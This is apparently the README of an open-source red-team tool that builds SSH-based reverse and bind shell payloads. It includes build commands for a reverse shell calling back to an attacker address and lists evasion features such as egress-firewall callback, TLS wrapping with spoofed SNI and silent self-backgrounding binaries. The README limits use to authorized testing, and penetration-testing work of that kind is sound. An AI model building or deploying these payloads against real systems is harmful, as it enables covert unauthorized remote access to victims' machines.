# shell-tunnel

Static SSH server for bind and reverse shells, PTY and SFTP

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="docs/assets/cover-dark.svg">
  <img src="docs/assets/cover-light.svg" alt="Shell Tunnel. Amber and blue light trails curve through a steel tunnel toward sunrise over a mountain lake." width="100%">
</picture>

```sh
# Reverse shell: cross-compile payload binaries and write a local handler script
./build.sh reverse 10.10.14.5:4444
./bin/handler-10-10-14-5-4444

# Bind shell: cross-compile payload binaries that listen on the target
./build.sh listen 8888
```

- **Reverse and bind modes:** `reverse` dials home through egress firewalls, retrying every 5 s with 15 s SSH keepalives; `listen` binds directly on the target.
- **Full PTY, SFTP, and forwarding:** `openpty` on Linux and ConPTY on Windows 10 17763+, built-in SFTP subsystem, and `-L`/`-R`/`-D` port forwarding through a stock `ssh` client.
- **Baked single-binary builds:** `./build.sh` embeds credentials (`-p` or ED25519 `-k`) and targets via ldflags, writes a `chmod 700` handler script, and prints ControlMaster connect commands on callback.
- **TLS wrapping and silent payloads:** `--tls` wraps SSH in TLS with ALPN and spoofed SNI (`--sni`); `--nocli` and `--daemonize` bake a flagless self-backgrounding binary.
- **Cross-platform static binaries:** Zero-CGO Go builds for Linux, Windows, and macOS with bracketed `[ok]`/`[!]`/`[x]`/`[i]` status output and `NO_COLOR` support.

## Documentation

- [Project Page](https://real-fruit-snacks.github.io/shell-tunnel/)
- [Usage, Build Options & Known Issues](docs/USAGE.md)
- [Prebuilt Releases](https://github.com/Real-Fruit-Snacks/shell-tunnel/releases/latest)
- [Changelog](CHANGELOG.md) · [Contributing](CONTRIBUTING.md) · [Security](SECURITY.md)
- [Issues](https://github.com/Real-Fruit-Snacks/shell-tunnel/issues): questions and bug reports

## Reporting an issue

Keep personal details and private system names out of public reports.
Check screenshots for account details before sharing them.
Use the [security policy](SECURITY.md) for sensitive reports.

## License

[GPLv3](LICENSE), preservation fork of [Ferdinor's undertow](https://github.com/Ferdinor) (2021). For authorized security testing with explicit written permission only.
